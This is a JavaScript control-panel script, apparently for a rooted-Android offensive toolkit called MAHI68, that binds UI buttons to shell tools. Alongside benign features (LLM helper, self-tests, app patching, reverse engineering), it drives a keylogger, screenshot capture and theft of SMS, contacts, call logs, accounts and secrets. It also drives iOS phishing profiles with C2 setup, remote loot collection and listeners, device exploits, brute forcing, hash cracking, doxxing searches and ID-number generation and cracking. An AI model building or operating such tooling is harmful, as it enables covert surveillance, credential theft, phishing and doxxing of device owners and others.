  await sh("tools/llm.sh", "cmd " + sq(req));
  await llmRefresh();
}

async function llmExplain() {
  const txt = $("llm-txt").value.trim();
  if (!txt) { toast("command or text empty"); return; }
  out("[MAHI68] offline llm · explain …");
  await sh("tools/llm.sh", "explain " + sq(txt));
  await llmRefresh();
}

// ---------------------------------------------------------------------------
// guide · selftest board
// ---------------------------------------------------------------------------
async function stRun(mode) {
  const m = mode || "";
  const label = m === "full" ? "full (+gzip)" : m === "model" ? "model inference" : "quick";
  $("st-sum").textContent = "running " + label + " test …";
  $("st-list").innerHTML = "";
  const r = await kexec(`sh ${sq(MOD + "/tools/selftest.sh")} ${m}`);
  const text = [r.stdout, r.stderr].filter(Boolean).join("\n");
  let pass = 0, fail = 0;
  const rows = [];
  text.split(/\r?\n/).forEach((line) => {
    if (!line) return;
    const p = line.split("|");
    if (p[0] === "PASS" || p[0] === "FAIL") {
      const okRow = p[0] === "PASS";
      if (okRow) pass++; else fail++;
      rows.push(
        `<div class="trow ${okRow ? "ok" : "bad"}"><span class="tbadge">${okRow ? "ok" : "fail"}</span>` +
        `<div class="tmain"><div class="tname"><span class="tarea">${esc(p[1] || "")}</span>${esc(p[2] || "")}</div>` +
        `<div class="tdetail">${esc(p.slice(3).join("|"))}</div></div></div>`
      );
    } else if (p[0] === "SUMMARY") {
      const a = parseInt(p[1], 10), b = parseInt(p[2], 10);
      if (Number.isFinite(a)) pass = a;
      if (Number.isFinite(b)) fail = b;
    }
  });
  $("st-sum").innerHTML = `<b>${pass}</b> passed · <b>${fail}</b> failed` +
    (fail ? " — fix the failed rows first" : " — clean board");
  $("st-list").innerHTML = rows.join("") || `<div class="trow bad"><span class="tbadge">none</span><div class="tmain"><div class="tname">no test output</div><div class="tdetail">exit ${r.errno}</div></div></div>`;
  out(text || ("[MAHI68] selftest: no output, exit " + r.errno));
}

// ---------------------------------------------------------------------------
// revanced presets + module builder
// ---------------------------------------------------------------------------
function rvPkg() {
  const typed = $("rv-pkg").value.trim();
  if (typed) return typed;
  const sel = $("rv-preset");
  const opt = sel && sel.options[sel.selectedIndex];
  return (opt && opt.dataset.pkg) || "";
}
function rvOpts() {
  let a = "";
  const pt = $("rv-patches").value.trim();
  if (pt) a += ` --patches ${sq(pt)}`;
  const op = $("rv-options").value.trim();
  if (op) a += ` --options ${sq(op)}`;
  return a;
}
async function rvRun(args) { await sh("tools/revanced.sh", args); }
function rvShow() {
  const id = $("rv-preset").value || "generic";
  rvRun(`show ${sq(id)}`);
}
function rvWrite() {
  const id = $("rv-preset").value || "generic";
  const sel = $("rv-preset");
  const opt = sel && sel.options[sel.selectedIndex];
  const presetPkg = (opt && opt.dataset.pkg) || "";
  const typed = $("rv-pkg").value.trim();
  let args = `preset ${sq(id)}`;
  if (typed && typed !== presetPkg) args += ` --pkg ${sq(typed)}`;
  rvRun(args + rvOpts());
}
function rvModule() {
  const pkg = rvPkg();
  const apk = $("rv-apk").value.trim();
  if (!pkg) { toast("type a package (generic preset has none)"); return; }
  if (!apk) { toast("patched apk path empty"); return; }
  const id = $("rv-preset").value || "generic";
  rvRun(`module ${sq(pkg)} ${sq(apk)} --preset ${sq(id)}`);
}

// ---------------------------------------------------------------------------
// osint · brazilian docs + public lookups
// ---------------------------------------------------------------------------
async function osRun(args) { await sh("tools/osint.sh", args); }
function osDoc(action) {
  const t = $("os-type").value || "cpf";
  const v = $("os-num").value.trim();
  if (!v) { toast("document number empty"); return; }
  osRun(`${t} ${action} ${sq(v)}`);
}
function osGen(alpha) {
  const t = $("os-type").value || "cpf";
  let args = `gen ${sq(t)}`;
  if (alpha && (t === "cnpj" || t === "placa")) args += " --alpha";
  osRun(args);
}
function osVal(id, fb) {
  const el = $(id);
  return el ? el.value.trim() : fb;
}
async function osExtract() {
  const t = $("os-text").value;
  if (!t.trim()) { toast("text empty"); return; }
  const p = "/data/local/tmp/anon_osint.txt";
  await kexec(`printf '%s' ${sq(t)} > ${p}`);
  await osRun(`extract ${sq(p)}`);
}

// ---------------------------------------------------------------------------
// xposed / lsposed module RE + repo search
// ---------------------------------------------------------------------------
async function xpRun(args) { await sh("tools/xposed.sh", args); }
function xpVal(id) { const el = $(id); return el ? el.value.trim() : ""; }
function xpModules() {
  const f = xpVal("xp-pkg");
  xpRun(f ? `modules ${sq(f)}` : "modules");
}
function xpInspect() {
  const f = xpVal("xp-apk");
  if (!f) { toast("apk path empty"); return; }
  xpRun(`apk ${sq(f)}`);
}
function xpSearch() {
  const q = xpVal("xp-query");
  xpRun(q ? `search ${sq(q)}` : "help");
}
function xpInfo() {
  const p = xpVal("xp-pkg");
  if (!p) { toast("package empty"); return; }
  xpRun(`info ${sq(p)}`);
}
function xpPull() {
  const p = xpVal("xp-pkg");
  if (!p) { toast("package empty"); return; }
  xpRun(`pull ${sq(p)}`);
}

// ---------------------------------------------------------------------------
// re — apk/dex decompile (garlic) + classes/elf/strings/hex/grep + modes/presets
// ---------------------------------------------------------------------------
async function reRun(args) { await sh("tools/re.sh", args); }
function reVal(id) { const el = $(id); return el ? el.value.trim() : ""; }
function reNeedFile() {
  const f = reVal("re-file");
  if (!f) { toast("file path empty"); return ""; }
  return f;
}
function reWithPat(sub) {
  const f = reNeedFile(); if (!f) return;
  const p = reVal("re-pat");
  reRun(p ? `${sub} ${sq(f)} ${sq(p)}` : `${sub} ${sq(f)}`);
}
function reInfo()     { reWithPat("info"); }
function reApk()      { reWithPat("apk"); }
function reManifest() { reWithPat("manifest"); }
function reList()     { reWithPat("list"); }
function reClasses()  { reWithPat("classes"); }
function reElf()      { reWithPat("elf"); }
function reStrings()  { reWithPat("strings"); }
function reDecompile(mode) {
  const f = reNeedFile(); if (!f) return;
  const o = reVal("re-out");
  reRun(o ? `${mode} ${sq(f)} ${sq(o)}` : `${mode} ${sq(f)}`);
}
function reJava()  { reDecompile("java"); }
function reSmali() { reDecompile("smali"); }
function reGrep() {
  const d = reNeedFile(); if (!d) return;
  const p = reVal("re-pat");
  if (!p) { toast("pattern empty"); return; }
  reRun(`grep ${sq(d)} ${sq(p)}`);
}
function reHex() {
  const f = reNeedFile(); if (!f) return;
  const num = (s, d) => (/^[0-9]+$/.test(s) ? s : d);
  const off = num(reVal("re-off"), "0");
  const len = num(reVal("re-len"), "128");
  reRun(`hex ${sq(f)} ${sq(off)} ${sq(len)}`);
}
function reModeRun() {
  const sel = $("re-mode");
  const mode = sel ? sel.value : "";
  if (!mode) { toast("pick a mode or preset"); return; }
  const f = reNeedFile(); if (!f) return;
  const p = reVal("re-pat");
  const o = reVal("re-out");
  if (mode.startsWith("preset:")) {
    const name = mode.slice(7);
    reRun(o ? `preset ${name} ${sq(f)} ${sq(o)}` : `preset ${name} ${sq(f)}`);
    return;
  }
  if (mode === "scan") { reRun(p ? `scan ${sq(f)} ${sq(p)}` : `scan ${sq(f)}`); return; }
  if (mode === "callgraph") { reRun(o ? `callgraph ${sq(f)} ${sq(o)}` : `callgraph ${sq(f)}`); return; }
  if (mode === "disasm") {
    if (o) reRun(p ? `disasm ${sq(f)} ${sq(p)} ${sq(o)}` : `disasm ${sq(f)} "" ${sq(o)}`);
    else reRun(p ? `disasm ${sq(f)} ${sq(p)}` : `disasm ${sq(f)}`);
    return;
  }
  if (mode === "entropy" || mode === "dex" || mode === "flags" || mode === "audit" || mode === "harden") {
    reRun(`${mode} ${sq(f)}`); return;
  }
  if (mode === "disarm") {
    if (!p) { toast("type symbol or 0xaddr in pattern"); return; }
    const n = /^[0-9]+$/.test(reVal("re-len")) ? reVal("re-len") : "80";
    reRun(`disarm ${sq(f)} ${sq(p)} ${sq(n)}`); return;
  }
  if (mode === "xref" || mode === "funcs" || mode === "imports" || mode === "gadgets") {
    const n = /^[0-9]+$/.test(reVal("re-len")) ? reVal("re-len") : "";
    const args = [sq(f), sq(p)];
    if (n) args.push(sq(n));
    reRun(`${mode} ${args.join(" ")}`); return;
  }
  if (mode === "axml") { reRun(`axml dec ${sq(f)}`); return; }
  if (mode === "axml-attrs") {
    reRun(p ? `axml attrs ${sq(f)} ${sq(p)}` : `axml attrs ${sq(f)}`);
    return;
  }
  if (mode === "pcap") {
    const n = /^[0-9]+$/.test(reVal("re-len")) ? reVal("re-len") : "12";
    reRun(p ? `pcap ${sq(f)} ${sq(n)} ${sq(p)}` : `pcap ${sq(f)} ${sq(n)}`);
    return;
  }
  reRun(p ? `${mode} ${sq(f)} ${sq(p)}` : `${mode} ${sq(f)}`);
}

// ---------------------------------------------------------------------------
// modules
// ---------------------------------------------------------------------------
async function mRun(args) { await sh("tools/modules.sh", args); }
async function mNeed(sub) {
  const id = $("m-id").value.trim(); if (!id) { toast("module id empty"); return; }
  mRun(`${sub} ${sq(id)}`);
}
async function mInstall() {
  const f = $("m-zip").value.trim(); if (!f) { toast("zip path empty"); return; }
  mRun(`install ${sq(f)}`);
}

// ---------------------------------------------------------------------------
// bind
// ---------------------------------------------------------------------------
window.addEventListener("DOMContentLoaded", async () => {
  document.querySelectorAll(".tabs button").forEach((b) => {
    b.addEventListener("click", () => activate(b.dataset.tab));
  });
  $("btn-clearout").onclick = () => out("[MAHI68] ready");
  const con = $("console"), chead = $("chead");
  if (con && chead) chead.addEventListener("click", (e) => {
    if (e.target && e.target.id === "btn-clearout") return;
    con.classList.toggle("open");
  });

  // home
  $("btn-start").onclick = startAgent;
  $("btn-stop").onclick = stopAgent;
  $("btn-restart").onclick = restartAgent;
  $("btn-refresh").onclick = refresh;
  $("btn-snap").onclick = collectNow;
  $("btn-shot").onclick = shotNow;
  $("btn-keylog").onclick = keylogToggle;
  $("btn-log").onclick = showLog;
  $("btn-report").onclick = genReport;
  $("btn-save").onclick = saveConfig;
  $("btn-run").onclick = runCmd;
  // agents
  if ($("ag-run")) {
    const agVal = () => ($("ag-agent").value || "orq");
    $("ag-run").onclick = () => {
      const t = ($("ag-task").value || "").trim();
      if (!t) return toast("digite uma tarefa");
      sh("tools/agents.sh", `run ${sq(agVal())} ${sq(t)}`);
    };
    $("ag-list").onclick = () => sh("tools/agents.sh", "list");
    $("ag-tools").onclick = () => sh("tools/agents.sh", `tools ${sq(agVal())}`);
    $("ag-inbox").onclick = () => sh("tools/agents.sh", `inbox ${sq(agVal())}`);
    $("ag-sync").onclick = () => sh("tools/agents.sh", "sync");
    $("ag-update").onclick = () => sh("tools/agents.sh", "update");
    $("ag-stats").onclick = () => sh("tools/agents.sh", "stats");
    $("ag-search").onclick = () => {
      const q = ($("ag-q").value || "").trim();
      if (!q) return toast("digite a busca");
      sh("tools/agents.sh", `mem search ${sq(q)} ${sq(agVal())}`);
    };
    $("ag-mem").onclick = () => sh("tools/agents.sh", `mem list ${sq(agVal())} 20`);
    $("ag-share").onclick = () => {
      const l = ($("ag-lesson").value || "").trim();
      if (!l) return toast("digite a lição");
      sh("tools/agents.sh", `share ${sq(agVal())} ${sq(l)}`);
    };
  }
  if ($("btn-termux")) $("btn-termux").onclick = () => sh("tools/termux.sh", "install");
  $("cmd").addEventListener("keydown", (e) => { if (e.key === "Enter") runCmd(); });

  // recon / net / wifi
  $("t-scan").onclick = tScan;
  $("t-ping").onclick = tPing;
  $("t-dns").onclick = tDns;
  $("t-http").onclick = tHttp;
  $("t-banner").onclick = tBanner;
  $("t-conns").onclick = () => tNet("conns");
  $("t-arp").onclick = () => tNet("arp");
  $("t-iface").onclick = () => tNet("iface");
  $("t-rules").onclick = () => tNet("rules");
  $("t-wscan").onclick = () => tWifi("scan");
  $("t-wstatus").onclick = () => tWifi("status");
  $("t-wpsk").onclick = () => tWifi("psk");

  // creds / payload / hash
  $("t-sms").onclick = () => tCreds("sms");
  $("t-contacts").onclick = () => tCreds("contacts");
  $("t-calls").onclick = () => tCreds("calls");
  $("t-accounts").onclick = () => tCreds("accounts");
  $("t-secrets").onclick = () => tCreds("secrets");
  $("t-gen").onclick = tGen;
  $("t-crack").onclick = tCrack;
  $("t-hashid").onclick = tHashId;

  // ios
  $("i-build").onclick = iosProfile;
  $("i-phish").onclick = iosPhish;
  $("i-export").onclick = iosExport;
  $("i-c2fill").onclick = iosC2Fill;
  if ($("fx-tweak")) {
    $("fx-tweak").onclick = fxTweak;
    $("fx-app").onclick = fxApp;
    $("fx-inject").onclick = fxInject;
    $("fx-list").onclick = () => fxRun("list");
    $("fx-info").onclick = () => fxRun("info");
    $("fx-fetch").onclick = () => fxRun("fetch");
  }
  if ($("ig-kit")) {
    $("ig-kit").onclick = () => iosGrab("kit");
    $("ig-serve").onclick = () => iosGrab("serve");
    $("ig-stop").onclick = () => iosGrab("stop");
    $("ig-status").onclick = () => iosGrab("status");
    $("ig-caps").onclick = () => iosGrab("captures 20");
    $("ig-pull").onclick = () => iosGrab("pull");
    $("ig-open").onclick = () => iosGrab("open");
  }
  if ($("d-gen")) {
    $("d-gen").onclick = () => dorksGen(false);
    $("d-ai").onclick = () => dorksGen(true);
    $("d-search").onclick = dorksSearch;
    $("d-open").onclick = dorksOpen;
    $("d-doxx").onclick = () => dorksDoxx(false);
    $("d-doxx-open").onclick = () => dorksDoxx(true);
  }

  // github pack
  $("g-nmap").onclick = gNmap;
  $("g-httpx").onclick = gHttpx;
  $("g-curl").onclick = gCurl;
  $("g-gobuster").onclick = gGobuster;
  $("g-ffuf").onclick = gFfuf;
  $("g-katana").onclick = gKatana;
  $("g-nuclei").onclick = gNuclei;
  $("g-templates").onclick = gTemplates;
  $("g-subfinder").onclick = gSubfinder;
  $("g-dnsx").onclick = gDnsx;
  $("g-gobusterdns").onclick = gGobusterDns;
  $("g-list").onclick = gList;
  $("g-sqlite").onclick = gSqlite;
  $("g-tcd-on").onclick = gTcdOn;
  $("g-tcd-off").onclick = gTcdOff;
  $("g-tcd-log").onclick = gTcdLog;

  // apps
  $("a-list").onclick = () => aList("list -3");
  $("a-all").onclick = () => aList("list all");
  $("a-hack").onclick = () => aList("hack");
  $("a-search").onclick = aSearch;
  $("a-running").onclick = () => aRun("running");
  $("a-info").onclick = () => aNeed("info");
  $("a-perms").onclick = () => aNeed("perms");
  $("a-path").onclick = () => aNeed("path");
  $("a-launch").onclick = () => aNeed("launch");
  $("a-stop").onclick = () => aNeed("stop");
  $("a-clear").onclick = () => aNeed("clear");
  $("a-disable").onclick = () => aNeed("disable");
  $("a-enable").onclick = () => aNeed("enable");
  $("a-uninstall").onclick = () => aNeed("uninstall");
  $("a-install").onclick = aInstall;

  // appmod
  $("am-scan").onclick = () => amNeed("scan");
  $("am-prefs").onclick = () => amNeed("prefs");
  $("am-unlock").onclick = () => amNeed("unlock");
  $("am-revanced").onclick = () => amRun(`revanced` + (amPkg() ? ` ${sq(amPkg())}` : ""));
  $("am-pull").onclick = () => amNeed("apk");
  $("am-badging").onclick = amBadging;
  $("am-perms").onclick = amPerms;
  $("am-zipalign").onclick = amZipalign;

  // brute
  $("b-wordlists").onclick = bWordlists;
  $("b-start").onclick = bStart;

  // remote
  $("r-status").onclick = () => rRun("status");
  $("r-devices").onclick = () => rRun("devices");
  $("r-loot").onclick = () => rRun("loot");
  $("r-results").onclick = () => rRun("results");
  $("r-ios").onclick = () => rRun("ios");
  $("r-queue").onclick = rQueue;
  $("r-q-snap").onclick = () => rQuick("@snapshot");
  $("r-q-shot").onclick = () => rQuick("@screenshot");
  $("r-q-id").onclick = () => rQuick("id");
  $("r-q-apps").onclick = () => rQuick("pm list packages -3 --user 0");
  $("r-listen").onclick = rListen;
  $("r-listen-stop").onclick = () => rRun("stop-listen");
  $("r-connect").onclick = rConnect;

  // exploit
  $("e-check").onclick = () => eRun("check");
  $("e-matrix").onclick = () => eRun("matrix");
  $("e-list").onclick = () => eRun("list");
  $("e-local").onclick = () => eRun("local");
  $("e-devices").onclick = () => eRun("devices");
  $("e-connect").onclick = eConnect;
  $("e-mtk").onclick = eMtk;
  $("e-shell").onclick = eShell;
  $("e-shellcmd").addEventListener("keydown", (e) => { if (e.key === "Enter") eShell(); });
  $("e-zygote").onclick = () => eZygote("");
  $("e-z11").onclick = () => eZygote("11");
  $("e-z12").onclick = () => eZygote("12");

  // revanced
  $("rv-preset").addEventListener("change", () => {
    const sel = $("rv-preset");
    const opt = sel.options[sel.selectedIndex];
    $("rv-pkg").value = (opt && opt.dataset.pkg) || "";
  });
  $("rv-list").onclick = () => rvRun("list");
  $("rv-show").onclick = rvShow;
  $("rv-write").onclick = rvWrite;
  $("rv-module").onclick = rvModule;
  $("rv-modules").onclick = () => rvRun("modules");

  // osint
  $("os-check").onclick = () => osDoc("check");
  $("os-mask").onclick = () => osDoc("mask");
  $("os-crack").onclick = () => osDoc("crack");
  $("os-gen").onclick = () => osGen(false);
  $("os-genalpha").onclick = () => osGen(true);
  $("os-lookup").onclick = () => {
    const v = osVal("os-cnpj", "");
    if (!v) { toast("cnpj empty"); return; }
    osRun(`cnpj lookup ${sq(v)}`);
  };
  $("os-cepbtn").onclick = () => {
    const v = osVal("os-cep", "");
    if (!v) { toast("cep empty"); return; }
    osRun(`cep ${sq(v)}`);
  };
  $("os-dddbtn").onclick = () => {
    const v = osVal("os-ddd", "");
    osRun(v ? `ddd ${sq(v)}` : "ddd");
  };
  $("os-phonebtn").onclick = () => {
    const v = osVal("os-phone", "");
    if (!v) { toast("phone empty"); return; }
    osRun(`phone ${sq(v)}`);
  };
  $("os-emailbtn").onclick = () => {
    const v = osVal("os-email", "");
    if (!v) { toast("email empty"); return; }
    osRun(`email ${sq(v)}`);
  };
  $("os-userbtn").onclick = () => {
    const v = osVal("os-user", "");
    if (!v) { toast("username empty"); return; }
    osRun(`user ${sq(v)}`);
  };
  $("os-domainbtn").onclick = () => {
    const v = osVal("os-domain", "");
    if (!v) { toast("domain empty"); return; }
    osRun(`domain ${sq(v)}`);
  };
  $("os-ipbtn").onclick = () => {
    const v = osVal("os-ip", "");
    if (!v) { toast("ip empty"); return; }
    osRun(`ip ${sq(v)}`);
  };
  $("os-extract").onclick = osExtract;

  // xposed
  $("xp-modules").onclick = xpModules;
  $("xp-inspect").onclick = xpInspect;
  $("xp-search").onclick = xpSearch;
  $("xp-info").onclick = xpInfo;
  $("xp-pull").onclick = xpPull;
  $("xp-help").onclick = () => xpRun("help");
  $("xp-apk").addEventListener("keydown", (e) => { if (e.key === "Enter") xpInspect(); });
  $("xp-query").addEventListener("keydown", (e) => { if (e.key === "Enter") xpSearch(); });
  $("xp-pkg").addEventListener("keydown", (e) => { if (e.key === "Enter") xpInfo(); });

  // re
  $("re-info").onclick = reInfo;
  $("re-apk").onclick = reApk;
  $("re-manifest").onclick = reManifest;
  $("re-list").onclick = reList;
  $("re-java").onclick = reJava;
  $("re-smali").onclick = reSmali;
  $("re-classes").onclick = reClasses;
  $("re-elf").onclick = reElf;
  $("re-strings").onclick = reStrings;
  $("re-grep").onclick = reGrep;
  $("re-hex").onclick = reHex;
  $("re-help").onclick = () => reRun("help");
  $("re-mode-run").onclick = reModeRun;
  $("re-presets").onclick = () => reRun("presets");
  $("re-file").addEventListener("keydown", (e) => { if (e.key === "Enter") reInfo(); });
  $("re-pat").addEventListener("keydown", (e) => { if (e.key === "Enter") reStrings(); });

  // guide · selftest
  $("st-run").onclick = () => stRun("");
  $("st-full").onclick = () => stRun("full");
  $("st-model").onclick = () => stRun("model");

  // llm
  $("llm-toggle").onclick = llmToggle;
  $("llm-status").onclick = llmStatus;
  $("llm-cmd").onclick = llmCmd;
  $("llm-explain").onclick = llmExplain;
  $("llm-req").addEventListener("keydown", (e) => { if (e.key === "Enter") llmCmd(); });
  $("llm-txt").addEventListener("keydown", (e) => { if (e.key === "Enter") llmExplain(); });

  // modules
  $("m-list").onclick = () => mRun("list");
  $("m-dirs").onclick = () => mRun("dirs");
  $("m-info").onclick = () => mNeed("info");
  $("m-enable").onclick = () => mNeed("enable");
  $("m-disable").onclick = () => mNeed("disable");
  $("m-remove").onclick = () => mNeed("remove");
  $("m-delete").onclick = () => mNeed("delete");
  $("m-install").onclick = mInstall;
  $("m-reboot").onclick = () => mRun("reboot");
  $("m-search").onclick = () => {
    const q = $("m-id").value.trim();
    mRun(q ? `search ${sq(q)}` : "search");
  };
  $("m-remote").onclick = () => mNeed("remote");
  $("m-pull").onclick = () => mNeed("pull");
  $("m-audit").onclick = () => {
    const z = $("m-zip").value.trim();
    if (z) mRun(`audit ${sq(z)}`); else mNeed("audit");
  };

  // mode + presets + looks
  $("mode-toggle").onclick = async () => {
    const t = currentTheme();
    t.mode = document.documentElement.dataset.mode === "simple" ? "advanced" : "simple";
    syncThemeInputs(t);
    applyPrefs(t, true);
    ensureVisibleTab();
    await writeConfig(false);
    toast(t.mode + " mode");
  };
  document.querySelectorAll("[data-preset]").forEach((b) => {
    b.addEventListener("click", () => runPreset(b.dataset.preset));
  });
  document.querySelectorAll(".lookbtn").forEach((b) => {
    b.addEventListener("click", () => applyLook(b.dataset.look));
  });
  ["p-mode", "p-density", "p-radius", "p-font", "p-fx"].forEach((id) => {
    const el = $(id);
    if (el) el.addEventListener("change", () => {
      const t = currentTheme();
      applyPrefs(t, true);
      ensureVisibleTab();
    });
  });

  // theme
  document.querySelectorAll(".swatch").forEach((b) => {
    b.addEventListener("click", () => presetTheme(b.dataset.accent));
  });
  document.querySelectorAll(".skinbtn").forEach((b) => {
    b.addEventListener("click", () => applySkin(b.dataset.skin, true));
  });
  $("p-picker").addEventListener("input", () => { $("p-accent").value = $("p-picker").value; applyTheme(currentTheme()); });
  $("p-accent").addEventListener("input", () => {
    const v = $("p-accent").value.trim();
    if (/^#[0-9a-fA-F]{6}$/.test(v)) $("p-picker").value = v;
    applyTheme(currentTheme());
  });
  $("p-label").addEventListener("input", () => applyTheme(currentTheme()));
  $("p-sigil").addEventListener("input", () => applyTheme(currentTheme()));
  if ($("p-tag")) $("p-tag").addEventListener("input", () => applyTheme(currentTheme()));
  $("p-save").onclick = saveConfig;
  $("p-reset").onclick = resetTheme;

  // restore last tab + config
  let saved = "home";
  try { saved = localStorage.getItem("anon_tab") || "home"; } catch (e) {}
  const savedBtn = document.querySelector(`.tabs button[data-tab="${saved}"]`);
  if (!document.querySelector(`.tab#tab-${saved}`)) saved = "home";
  else if (savedBtn && savedBtn.dataset.lvl === "adv" && document.documentElement.dataset.mode === "simple") saved = "home";
  activate(saved);

  await loadConfig();
  await refresh();
  await llmRefresh();
  setInterval(() => { refresh(); llmRefresh(); }, 5000);
});
